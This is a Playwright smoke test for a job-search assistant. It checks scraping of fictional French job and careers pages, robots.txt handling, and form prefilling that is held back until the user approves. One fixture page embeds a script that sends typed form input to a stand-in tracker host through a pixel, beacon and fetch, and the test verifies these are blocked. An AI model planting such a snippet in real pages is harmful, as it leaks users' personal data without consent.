// Offline browser smoke test. All requests are fulfilled from synthetic HTML;
// production navigation never uses this fixture launch or bypasses its sandbox.
import assert from "node:assert/strict";
import {DatabaseSync} from "node:sqlite";
import {openPublicSite,searchBrowser} from "../lib/browser-search.mjs";
import {applicationPrefill} from "../server/modules/applications/prefill.mjs";
import {PLATFORMS,publicationCollector} from "../server/modules/watch/publications.mjs";
const {chromium}=await import("playwright");
const host="https://candidat.francetravail.fr",jobPath="/offres/recherche/detail/123456",secondJob="/offres/recherche/detail/123457";
const job={ "@type":"JobPosting",title:"Support SQL fictif",hiringOrganization:{name:"Société fictive"},description:"Support SQL, 2 ans d'expérience.",jobLocation:{address:{addressLocality:"Paris",addressCountry:"FR"}},datePosted:new Date().toISOString(),url:host+jobPath};
const pages={
 "/robots.txt":{body:"User-agent: *\nAllow: /",contentType:"text/plain; charset=utf-8"},
 "/offres/recherche":{body:'<html lang="fr"><head><title>Offres de test</title></head><body><a href="'+jobPath+'">Offre fictive</a><a href="'+secondJob+'">Autre annonce fictive</a><img src="https://example.invalid/blocked.png"></body></html>',contentType:"text/html; charset=utf-8"},
 [jobPath]:{body:'<html lang="fr"><head><title>Fiche fictive</title><script type="application/ld+json">'+JSON.stringify(job)+'</script></head><body>Support SQL fictif</body></html>',contentType:"text/html; charset=utf-8"},
 [secondJob]:{body:'<html lang="fr"><head><title>Deuxième fiche</title></head><body><main><h1>DBA SQL fictif</h1><dl><dt>Entreprise</dt><dd>Autre société fictive</dd><dt>Lieu</dt><dd>Paris</dd><dt>Contrat</dt><dd>CDI</dd></dl><h2>Description du poste</h2><p>Administration SQL, 3 ans d’expérience.</p></main></body></html>',contentType:"text/html; charset=utf-8"}
};
const html=body=>({body:'<html lang="fr"><head><meta charset="utf-8"><title>Page fictive</title></head><body>'+body+'</body></html>',contentType:"text/html; charset=utf-8"});
const text=body=>({body,contentType:"text/plain; charset=utf-8"}),posting=t=>'<script type="application/ld+json">'+JSON.stringify({"@type":"JobPosting",title:t,description:"<p>Oracle SQL</p>",datePosted:"2026-12-01"})+'</script><h1>'+t+'</h1>';
const social="https://mastodon.social",career="https://carrieres.example.org",closed="https://ferme.example.org";
const sites={[host]:pages,
 [social]:{"/robots.txt":text("User-agent: *\nDisallow: /interact/"),"/tags/supportsql":html('<article><a href="/@societe/1"><time datetime="2026-12-19T10:00:00Z">hier</time></a><span>Nom Personne Fictive</span><div class="status__content">Nous recrutons : support SQL. rh@example.org</div></article><article><div class="status__content">Sans lien ni date</div></article>')},
 [career]:{"/robots.txt":text(""),"/jobs":html('<a href="/jobs/1">Offre 1</a><a href="/jobs/prive">Offre 2</a><a href="https://autre.example.org/jobs/9">Autre site</a>'),"/jobs/1":html(posting("Support SQL")),"/jobs/prive":html("<h1>Connexion requise</h1>")},
 [closed]:{"/robots.txt":text("User-agent: *\nDisallow: /")}};
const visited=[];
let real;
const launch=async()=>{
 // The explicit executable path is only for a local offline test runner.
 const executablePath=process.env.JOBPILOT_BROWSER_TEST_EXECUTABLE;
 real=await chromium.launch({headless:true,...(executablePath?{executablePath}:{}),chromiumSandbox:false});
 return {close:()=>real.close(),newContext:async opts=>{
  const ctx=await real.newContext(opts);
  return {routeWebSocket:(...args)=>ctx.routeWebSocket(...args),newPage:()=>ctx.newPage(),
   route:(pattern,handler)=>ctx.route(pattern,route=>handler({
    request:()=>route.request(),abort:()=>route.abort(),
    // No network access in this test: substitute only known fixture pages.
    fetch:async()=>{const u=new URL(route.request().url()),fixture=sites[u.origin]?.[u.pathname];assert.ok(fixture,"Unexpected network request");visited.push(u.pathname);return {status:()=>200,fixture,dispose:async()=>{}};},
    fulfill:o=>route.fulfill(o.response?{status:200,...o.response.fixture}:o)
   }))};
 }};
};
try{
 const r=await searchBrowser("francetravail",{keywords:"SQL",location:"Paris",days:7,pages:1},{launch,wait:async()=>{}});
 assert.equal(r.results.length,2);assert.equal(r.results[0].company,"Société fictive");assert.equal(r.results[1].company,"Autre société fictive");
 assert.deepEqual(visited,["/robots.txt","/offres/recherche",jobPath,secondJob]);
 await real.close();
 // Publications publiques et pages carrières, lues par le même navigateur.
 const db=new DatabaseSync(":memory:"),saved=[],events=[];
 const collector=publicationCollector(db,{external:true,platforms:PLATFORMS,activity:{emit:type=>events.push(type)},resolve:async()=>["93.184.216.34"],
  // Site choisi : la page passe par notre transport à adresse vérifiée, puis elle est rendue à Chromium.
  page:async u=>{const fixture=sites[u.origin]?.[u.pathname];assert.ok(fixture,"Unexpected network request");visited.push(u.pathname);return {status:200,contentType:fixture.contentType,body:Buffer.from(fixture.body)};},
  watcher:{list:()=>({settings:{keywords:"Support SQL"}}),capture:(_profile,item)=>{saved.push(item);return {};}},
  open:async(...args)=>openPublicSite(args[0],{...args[1],launch,wait:async()=>{}})});
 collector.add("p1",{platform:"mastodon",auto:false,authorized:true});
 collector.add("p1",{platform:"careers",url:career+"/jobs",company:"Société fictive",auto:false,authorized:true});
 collector.add("p1",{platform:"careers",url:closed+"/jobs",company:"Site fermé",auto:false,authorized:true});
 visited.length=0;const read=await collector.collect("p1");assert.deepEqual([read.collected,read.sources],[2,3]);
 assert.deepEqual(saved.map(x=>x.url),[social+"/@societe/1",career+"/jobs/1"]);
 assert.equal(saved[0].text,"Nous recrutons : support SQL. [adresse masquée]");assert.match(saved[1].text,/Nous recrutons : Support SQL\nOracle SQL/);
 assert.deepEqual(collector.list("p1").map(x=>x.lastState),["ok","acces-refuse","acces-refuse"]);
 assert.ok(!visited.includes("/jobs/9"));assert.deepEqual(events,["watcher.publications.collected"]);
 console.log("Chromium : publications et page carrières lues, page à connexion et robots.txt respectés.");
 await real.close();
 // Portail de candidature fictif : le formulaire est rempli dans un vrai navigateur, rien ne part avant l'accord.
 const portal="https://boards.greenhouse.io",received=[];
 const page='<html lang="fr"><head><meta charset="utf-8"><title>Postuler</title></head><body><form method="post" action="/fictif/envoi"><label for="a">First Name *</label><input id="a" required><label>Last Name<input></label><label>Email<input type="email"></label><label>Resume/CV<input type="file" accept=".pdf"></label><label>Cover Letter<textarea></textarea></label><label>Gender<select><option>Homme</option><option>Femme</option></select></label><button>Submit</button></form><script>document.querySelector("form").addEventListener("input",()=>{fetch("/fictif/brouillon",{method:"POST",body:"x"}).catch(()=>{});new Image().src="https://mouchard.example/?v="+document.querySelector("#a").value;navigator.sendBeacon("/fictif/balise","x");});</script></body></html>';
 let shown;
 const portalLaunch=async()=>{const b=await chromium.launch({headless:true,...(process.env.JOBPILOT_BROWSER_TEST_EXECUTABLE?{executablePath:process.env.JOBPILOT_BROWSER_TEST_EXECUTABLE}:{}),chromiumSandbox:false});
  return {close:()=>b.close(),on:(...args)=>b.on(...args),newContext:async options=>{const c=await b.newContext(options);return {routeWebSocket:(...args)=>c.routeWebSocket(...args),newPage:async()=>(shown=await c.newPage()),route:(pattern,handler)=>c.route(pattern,route=>handler({request:()=>route.request(),abort:()=>route.abort(),continue:()=>{const q=route.request();received.push(q.method()+" "+new URL(q.url()).host+new URL(q.url()).pathname);return route.fulfill({status:200,contentType:"text/html; charset=utf-8",body:q.method()==="GET"?page:"<h1>Reçu</h1>"});}}))};}};};
 const dossier={id:"d1",profileId:"p1",revision:1,digest:"a",state:"approved",stale:false,snapshot:{body:"Lettre validée",answers:[],customQuestions:[]}};
 const prefill=applicationPrefill({launch:portalLaunch,guard:{assertExternal(){}},applications:{detail:()=>dossier,pdf:()=>Buffer.from("%PDF-1.4 fictif")},profiles:{requireProfile:()=>({name:"Marie Fictive",location:"Paris",cv:"marie@example.invalid"})}});
 const plan=await prefill.preview("d1",{url:portal+"/fictif/jobs/1",authorized:true});
 assert.deepEqual(plan.fields.map(f=>f.value),["Marie","Fictive","marie@example.invalid","CV-JobPilot.pdf","Lettre validée",""]);
 const filled=await prefill.fill("d1",{digest:plan.digest,confirm:true});assert.deepEqual(filled.refused,[]);
 assert.equal(await shown.locator("#a").inputValue(),"Marie");assert.equal(await shown.locator("input[type=file]").evaluate(e=>e.files[0].name),"CV-JobPilot.pdf");
 // Même un clic sur « Submit » ne sort pas tant que le candidat n'a pas donné son dernier accord.
 await shown.getByRole("button",{name:"Submit"}).click().catch(()=>{});await shown.waitForTimeout(300);
 assert.ok(received.every(r=>r.startsWith("GET boards.greenhouse.io/")),received.join());assert.ok(prefill.status("d1").blockedRequests>=3);
 prefill.release("d1",{confirm:true});await shown.goto(portal+"/fictif/jobs/1");await shown.locator("#a").fill("Marie");await shown.getByRole("button",{name:"Submit"}).click();await shown.getByText("Reçu").waitFor();
 assert.ok(received.includes("POST boards.greenhouse.io/fictif/envoi"));await prefill.close();
 console.log("Chromium : formulaire rempli, aucun envoi, brouillon, pixel ou balise avant le dernier accord.");
 console.log("Chromium : navigation et extraction JSON-LD/HTML sur 4 pages fictives réussies, zéro accès réseau.");
}finally{await real?.close().catch(()=>{});}
